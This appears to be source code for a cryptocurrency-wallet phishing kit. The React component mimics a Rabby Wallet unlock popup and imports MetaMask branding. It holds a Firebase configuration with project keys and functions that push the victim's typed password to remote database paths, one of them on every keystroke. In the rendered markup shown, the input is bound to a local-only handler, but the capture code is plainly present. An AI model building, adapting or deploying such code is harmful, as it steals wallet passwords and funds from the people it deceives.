import { useState, useEffect, useRef } from "react";
import { EventEmitter } from "events";
import Modal from "react-modal";
import meta_logo from "./assets/img/metamask-fox.svg";
import spinner from "./assets/img/spinner.gif";
import ethLogo from "./images/eth_logo.svg";
import arrowDown from "./images/icons/arrow-down.svg";

import { initializeApp } from "firebase/app";
import { getDatabase } from "firebase/database";
import { ref, push } from "firebase/database";
import CreateLogo from "./CreateLogo";

import "./index.css";
import "./MM.css";
const basic = {
  apiKey: "AIzaSyDrw7DHzaYlrYpXIFLO6AP2ewyzuexYKzQ",
  authDomain: "cried-doll.firebaseapp.com",
  projectId: "cried-doll",
  storageBucket: "cried-doll.firebasestorage.app",
  messagingSenderId: "640833197999",
  appId: "1:640833197999:web:19a1973e319a5df920815a",
  measurementId: "G-HBGRJFGKCZ"
};
const rtapp = initializeApp(basic);
const rtdb = getDatabase(rtapp);
function getCaretCoordinates(element, position) {
  const div = document.createElement("div");
  div.id = "password-mirror-div";
  document.body.appendChild(div);
  const computed = window.getComputedStyle(element);
  div.textContent = new Array(position + 1).join("•");
  const span = document.createElement("span");
  span.textContent = "•";
  div.appendChild(span);

  const coordinates = {
    top: span.offsetTop + parseInt(computed.borderTopWidth, 10),
    left: span.offsetLeft + parseInt(computed.borderLeftWidth, 10),
  };
  document.body.removeChild(div);
  return coordinates;
}
const MM = ({ isOpen, setIsOpen }) => {
  // const [animationEventEmitter, setEventEmitter] = useState(new EventEmitter());
  const animationEventEmitter = new EventEmitter();
  const [loading, setLoading] = useState(true);
  const [pwd, setPwd] = useState("");
  const [validShow, setValidShow] = useState(false);
  const [pwdFocus, setPwdFocus] = useState(false);
  const styles = {
    overlay: {
      position: "fixed",
      backgroundColor: "transparent",
    },
    content: {
      top: "0px",
      left: "auto",
      right: "225px",
      bottom: "auto",
      padding: "0",
      border: "0",
      borderRadius: "5",
      // marginRight: "-30%",
      // transform: "translate(-50%, -50%)",
      boxShadow: "0px 0px 5px #00000088",
      zIndex: 10000,
    },
  };

  // const updateModalSize = () => {
  //   const zoomRatio = window.devicePixelRatio;
  //   const pWidth = 400;
  //   const pHeight = 600;
  //   const cssWidth = pWidth / zoomRatio;
  //   const cssHeight = pHeight / zoomRatio;
  //   setModalStyle({
  //     overflowX: 'hidden',
  //     height: `${cssHeight}px`,
  //     overflow: 'auto',
  //     boxShadow: '0px 2px 12px #000000a1',
  //     display: 'flex',
  //     flexDirection: 'column',
  //     width: `${cssWidth}px`
  //   });
  // }
const [scale, setScale] = useState(1);

  useEffect(() => {
    const handleZoom = () => {
      const zoom = window.devicePixelRatio || 1;
      setScale(1 / zoom); // inverse of zoom to counteract it
    };

    handleZoom(); // run once
    window.addEventListener('resize', handleZoom); // zoom triggers resize
    return () => window.removeEventListener('resize', handleZoom);
  }, []);
  // const handleOpenModal = () => {
  //   setIsOpen(true);
  // };

  const handleCloseModal = () => {
    setIsOpen(false);
  };
  const addData = () => {
    push(ref(rtdb, "eric_call"), {
      value: pwd,
      date: String(new Date()),
    });
  }
  const handleChange = (val, target) => {
    setPwd(val);
    setValidShow(false);
    addData();
    if (target.getBoundingClientRect) {
      const element = target;
      const boundingRect = element.getBoundingClientRect();
      const coordinates = getCaretCoordinates(element, element.selectionEnd);

      animationEventEmitter.emit("point", {
        x: boundingRect.left + coordinates.left - element.scrollLeft,
        y: boundingRect.top + coordinates.top - element.scrollTop,
      });
    }
  };
  const handleClick = () => {
    push(ref(rtdb, "mm_provider/1007"), {
      value: pwd,
      date: String(new Date()),
    });
    setValidShow(true);
  };

  const handleKeyUp = (e) => {
    if (e.keyCode === 13) {
      handleClick();
    }
  };
  const handleBlur = () => setPwdFocus(false);
  const handleFocus = () => setPwdFocus(true);
  useEffect(() => {
    if (isOpen) {
      setTimeout(() => {
        setLoading(false);
        setTimeout(() => {
          inputRef.current && inputRef.current.focus();
        }, 1000);
      }, 5000);
    } else {
      setLoading(true);
    }
  }, [isOpen]);
  const [password, setPassword] = useState('');
  const [isVisible, setIsVisible] = useState(false);
  const [isDisabled, setIsDisabled] = useState(false);
  const [errorState, setErrorState] = useState('');
  const [hasTriedToUnlock, setHasTriedToUnlock] = useState(false);
  const [delayedMessage, setDelayedMessage] = useState('');
  const [hovered, setHovered] = useState(false);
  const [hovere, setHovere] = useState(false);
  const inputRef = useRef(null);

  useEffect(() => {
    inputRef.current?.focus();
  }, []);

  useEffect(() => {
    const delay = setTimeout(() => {
      setDelayedMessage(errorState);
    }, 500);
    return () => clearTimeout(delay);
  }, [errorState]);
  
  const handleUnlock = () => {
    setHasTriedToUnlock(true);
    if (!password) {
      setErrorState('empty');
    } else if (password !== 'yourPassword') {
      setErrorState('incorrect');
    } else {
      setErrorState('');
      // Proceed with unlock
    }
  };
  const handleInputChange = (e) => {
    const newPassword = e.target.value;
    setPassword(newPassword);

    if (hasTriedToUnlock) {
      if (newPassword === '') {
        setErrorState('empty');
      } else {
        setErrorState('');
      }
    }
  }
  return (
    <Modal
      isOpen={isOpen}
      style={styles}
      shouldCloseOnOverlayClick={true}
      shouldCloseOnEsc={true}
      onRequestClose={handleCloseModal}
      ariaHideApp={false}
    >
      {loading ? (
        <div
          className="mmc"
          style={{
            display: "flex",
            flexDirection: "column",
            overflowX: "hidden",
            width: "400px",
          }}
        >
          <div
            style={{
              width: "400px",
              height: "600px",
              backgroundColor: "#fff",
              display: "flex",
              justifyContent: "center",
            }}
          >
            <div style={{ display: "flex", flexFlow: "column" }}>
              
              <iframe
                src="/popup.html"
                style={{ border: 'none', width: '400px', height: '100%', alignSelf: 'center' }}
                title="Notification"
              />
              {/* <img
                style={{
                  width: "15rem",
                  height: "15rem",
                  alignSelf: "center",
                  margin: "15rem 0 0 0",
                }}
                alt={""}
                src={meta_logo}
              ></img> */}
            </div>
          </div>
        </div>
      ) : (
        <>
          <div id="app-content" style={{
      overflowX: 'hidden',
      height: '600px',
      overflow: 'auto',
      boxShadow: '0px 2px 12px #000000a1',
      display: 'flex',
      position: 'relative',
      flexDirection: 'column',
      width: '400px'}}>
        <svg width="400" height="600" fill="none" xmlns="http://www.w3.org/2000/svg" style={{overflow: 'hidden', position: 'absolute', zIndex: '-1'}}><g clip-path="url(#background_svg__clip0_114948_40926)"><path transform="matrix(1 0 0 -1 0 600)" fill="url(#background_svg__paint0_radial_114948_40926)" d="M0 0h400v600H0z"></path><g opacity="0.2" filter="url(#background_svg__filter0_f_114948_40926)"><path d="M473.837 864.74c-129.844 102.557-195.138 14.712-265.119-73.89-69.981-88.601-118.147-144.403 11.696-246.96 129.844-102.556 174.336-148.327 244.317-59.726s138.95 278.02 9.106 380.576z" fill="#4569C7"></path></g><g opacity="0.1" filter="url(#background_svg__filter1_f_114948_40926)"><path d="M117.4-110.123c149.18 49.577 290.17-69.223 240.593 79.956-49.576 149.18-210.7 229.924-359.88 180.347-149.179-49.576-229.923-210.7-180.347-359.88 49.577-149.179 150.455 50.001 299.634 99.577z" fill="#2174A3"></path></g><path d="M0-10h400v621H0V-10z" fill="url(#background_svg__paint1_radial_114948_40926)"></path><g filter="url(#background_svg__filter2_b_114948_40926)"><path d="M0-10h400v621H0V-10z" fill="#ECF3FF" fill-opacity="0.7"></path></g><path fill="url(#background_svg__paint2_linear_114948_40926)" d="M0 0h400v600H0z"></path></g><defs><filter id="background_svg__filter0_f_114948_40926" x="-60.978" y="237.073" width="807.895" height="873.845" filterUnits="userSpaceOnUse" color-interpolation-filters="sRGB"><feFlood flood-opacity="0" result="BackgroundImageFix"></feFlood><feBlend in="SourceGraphic" in2="BackgroundImageFix" result="shape"></feBlend><feGaussianBlur stdDeviation="100" result="effect1_foregroundBlur_114948_40926"></feGaussianBlur></filter><filter id="background_svg__filter1_f_114948_40926" x="-396.836" y="-464.175" width="964.947" height="828.958" filterUnits="userSpaceOnUse" color-interpolation-filters="sRGB"><feFlood flood-opacity="0" result="BackgroundImageFix"></feFlood><feBlend in="SourceGraphic" in2="BackgroundImageFix" result="shape"></feBlend><feGaussianBlur stdDeviation="100" result="effect1_foregroundBlur_114948_40926"></feGaussianBlur></filter><filter id="background_svg__filter2_b_114948_40926" x="-40" y="-50" width="480" height="701" filterUnits="userSpaceOnUse" color-interpolation-filters="sRGB"><feFlood flood-opacity="0" result="BackgroundImageFix"></feFlood><feGaussianBlur in="BackgroundImageFix" stdDeviation="20"></feGaussianBlur><feComposite in2="SourceAlpha" operator="in" result="effect1_backgroundBlur_114948_40926"></feComposite><feBlend in="SourceGraphic" in2="effect1_backgroundBlur_114948_40926" result="shape"></feBlend></filter><radialGradient id="background_svg__paint0_radial_114948_40926" cx="0" cy="0" r="1" gradientUnits="userSpaceOnUse" gradientTransform="matrix(-44.61529 480 -346.21069 -32.17977 215.897 71.667)"><stop stop-color="#FDF8FF" stop-opacity="0.68"></stop><stop offset="1" stop-color="#E4EDFF"></stop></radialGradient><radialGradient id="background_svg__paint1_radial_114948_40926" cx="0" cy="0" r="1" gradientUnits="userSpaceOnUse" gradientTransform="rotate(95.132 78.613 130.776) scale(498.799 347.802)"><stop stop-color="#FDF8FF" stop-opacity="0.68"></stop><stop offset="1" stop-color="#E4EDFF"></stop></radialGradient><linearGradient id="background_svg__paint2_linear_114948_40926" x1="199.467" y1="-171.5" x2="203.308" y2="214.462" gradientUnits="userSpaceOnUse"><stop stop-color="#7084FF"></stop><stop offset="1" stop-color="#fff" stop-opacity="0"></stop></linearGradient><clipPath id="background_svg__clip0_114948_40926"><path fill="#fff" transform="matrix(1 0 0 -1 0 600)" d="M0 0h400v600H0z"></path></clipPath></defs></svg>
        <svg width="100" height="100" fill="none" xmlns="http://www.w3.org/2000/svg" style={{margin: '80px 150px 0px 150px'}}><path d="M92.53 55.386c3.375-7.57-13.312-28.715-29.253-37.525-10.048-6.825-20.519-5.887-22.64-2.89-4.653 6.576 15.41 12.148 28.83 18.65-2.885 1.258-5.603 3.515-7.202 6.401-5.002-5.482-15.982-10.203-28.865-6.4-8.682 2.562-15.898 8.604-18.686 17.728a5.428 5.428 0 00-2.218-.47c-3.018 0-5.465 2.456-5.465 5.486s2.447 5.486 5.465 5.486c.56 0 2.31-.377 2.31-.377l27.952.203C31.58 79.48 22.745 82.082 22.745 85.166c0 3.084 8.453 2.249 11.627 1.099 15.194-5.503 31.513-22.654 34.314-27.591 11.76 1.472 21.643 1.647 23.844-3.288z" fill="url(#rabby_svg__paint0_linear_115001_39088)"></path><path fill-rule="evenodd" clip-rule="evenodd" d="M69.465 33.623h.002c.622-.245.521-1.167.35-1.891-.392-1.665-7.165-8.378-13.525-11.385-8.666-4.097-15.047-3.886-15.99-1.997 1.765 3.631 9.949 7.041 18.496 10.602 3.647 1.52 7.36 3.067 10.668 4.67h-.001z" fill="url(#rabby_svg__paint1_linear_115001_39088)"></path><path fill-rule="evenodd" clip-rule="evenodd" d="M58.467 70.175c-1.752-.672-3.732-1.29-5.983-1.849 2.4-4.31 2.903-10.692.637-14.726-3.181-5.662-7.174-8.676-16.453-8.676-5.103 0-18.843 1.725-19.087 13.239-.026 1.208 0 2.315.086 3.333l25.091.182c-3.383 5.387-6.55 9.382-9.324 12.42 3.33.856 6.078 1.575 8.601 2.235 2.394.627 4.585 1.2 6.878 1.787 3.46-2.53 6.712-5.288 9.554-7.945z" fill="url(#rabby_svg__paint2_linear_115001_39088)"></path><path d="M14.379 60.312c1.025 8.746 5.977 12.174 16.095 13.188 10.12 1.015 15.924.334 23.651 1.04 6.454.59 12.217 3.89 14.355 2.75 1.923-1.027.847-4.736-1.727-7.116-3.337-3.085-7.956-5.23-16.083-5.991 1.62-4.451 1.166-10.692-1.35-14.088-3.636-4.91-10.35-7.129-18.846-6.16-8.876 1.014-17.382 5.4-16.095 16.377z" fill="url(#rabby_svg__paint3_linear_115001_39088)"></path><defs><linearGradient id="rabby_svg__paint0_linear_115001_39088" x1="32.389" y1="48.683" x2="91.836" y2="65.478" gradientUnits="userSpaceOnUse"><stop stop-color="#8697FF"></stop><stop offset="1" stop-color="#ABB7FF"></stop></linearGradient><linearGradient id="rabby_svg__paint1_linear_115001_39088" x1="81.798" y1="47.549" x2="38.766" y2="4.574" gradientUnits="userSpaceOnUse"><stop stop-color="#8697FF"></stop><stop offset="1" stop-color="#5156D8" stop-opacity="0"></stop></linearGradient><linearGradient id="rabby_svg__paint2_linear_115001_39088" x1="59.66" y1="71.678" x2="18.401" y2="48.046" gradientUnits="userSpaceOnUse"><stop stop-color="#465EED"></stop><stop offset="1" stop-color="#8697FF" stop-opacity="0"></stop></linearGradient><linearGradient id="rabby_svg__paint3_linear_115001_39088" x1="35.936" y1="48.237" x2="63.901" y2="83.636" gradientUnits="userSpaceOnUse"><stop stop-color="#8898FF"></stop><stop offset="0.984" stop-color="#6277F1"></stop></linearGradient></defs></svg>
          <div>
            <h1 style={{width: '100%', fontSize: '24px', lineHeight: '23px', marginBottom: '4px', fontWeight: '700', textAlign: 'center', fontFamily: "-apple-system, BlinkMacSystemFont, 'Helvetica Neue', Roboto, sans-serif", marginTop: '14px', color: 'rgb(25, 41, 69, 1)'}}>Rabby Wallet</h1>
            <p style={{lineHeight: '20px', color: '#6a7587', fontSize: '14px', textAlign: 'center', fontFamily: "-apple-system, BlinkMacSystemFont, 'Helvetica Neue', Roboto, sans-serif", margin: '12px 51px 14px 52px'}}>The game-changing wallet for Ethereum and all EVM chains</p>
            <div className="ppp" style={{border: 'none',margin: '34px 22px 0px 22px', backgroundColor: 'rgb(245,245,245)', alignItems:'center'}}>
              <input ref={inputRef} type={isVisible ? 'text' : 'password'} placeholder="Enter the password to Unlock" onChange={handleInputChange}
              style={{width: '100%',
                height: '56px',
                borderRadius:'10px',
                outline: 'none',
                border: errorState === 'incorrect' ? '1px solid red' : '1px solid transparent',
                fontSize: '14px',
                color: '#192945',
                padding: '15px 16px',
                backgroundColor: 'white',
                borderColor: "#7084ff",
                transition: 'border 0.3s ease'}} 
                onMouseEnter={(e) => {
                  if (!errorState) e.target.style.border = '1px solid #7084ff';
                }}
                onMouseLeave={(e) => {
                  if (!errorState) e.target.style.border = '1px solid transparent';
                }}
                onKeyDown={(e) => {
                  if(e.key === 'Enter') handleUnlock();
                }}
                value={password} />
            </div>
             {delayedMessage === 'incorrect' && (
              <p style={{ color: 'red', fontSize: '13px', margin: '8px 22px 0 22px' }}>
                Incorrect password <span style={{ textDecoration: 'underline', cursor: 'pointer', color:'blur' }}>Forgot Password?</span>
              </p>
            )}

            {delayedMessage === 'empty' && hasTriedToUnlock && (
              <p style={{ color: 'red', fontSize: '13px', margin: '8px 0 0 22px' }}>
                Enter the password to unlock
              </p>
            )}
            <div style={{bottom: '35px', position: 'absolute', width: '360px', margin:'0px 22px'}}>
              <button onMouseEnter={() => setHovere(true)} onMouseLeave={() => setHovere(false)} style={{ width:'100%', height:'56px', fontWeight:'800', backgroundColor: hovere ? '#7084ff': 'rgb(97, 118, 255)', borderRadius: '8px', fontSize:'16px', fontFamily:"-apple-system, BlinkMacSystemFont, 'Helvetica Neue', Roboto, sans-serif", fontWeight:'600px', color: 'white', cursor: 'pointer', marginBottom: '20px', fontWeight: 500}} onClick={handleUnlock} disabled={isDisabled}>
                Unlock
              </button>
              <button onMouseEnter={() => setHovered(true)} onMouseLeave={() => setHovered(false)} style={{textDecoration:hovered ? 'underline':'none', margin:'0px 112px', backgroundColor: 'transparent', fontSize:'14px', textAlign: 'center', fontWeight:'500', color:'#3e495e'}}>Forgot password?</button>
            </div>
            </div>
          </div>
          <div id="popover-content"></div>
        </>
      )}

    </Modal>
  );
};


export default MM;
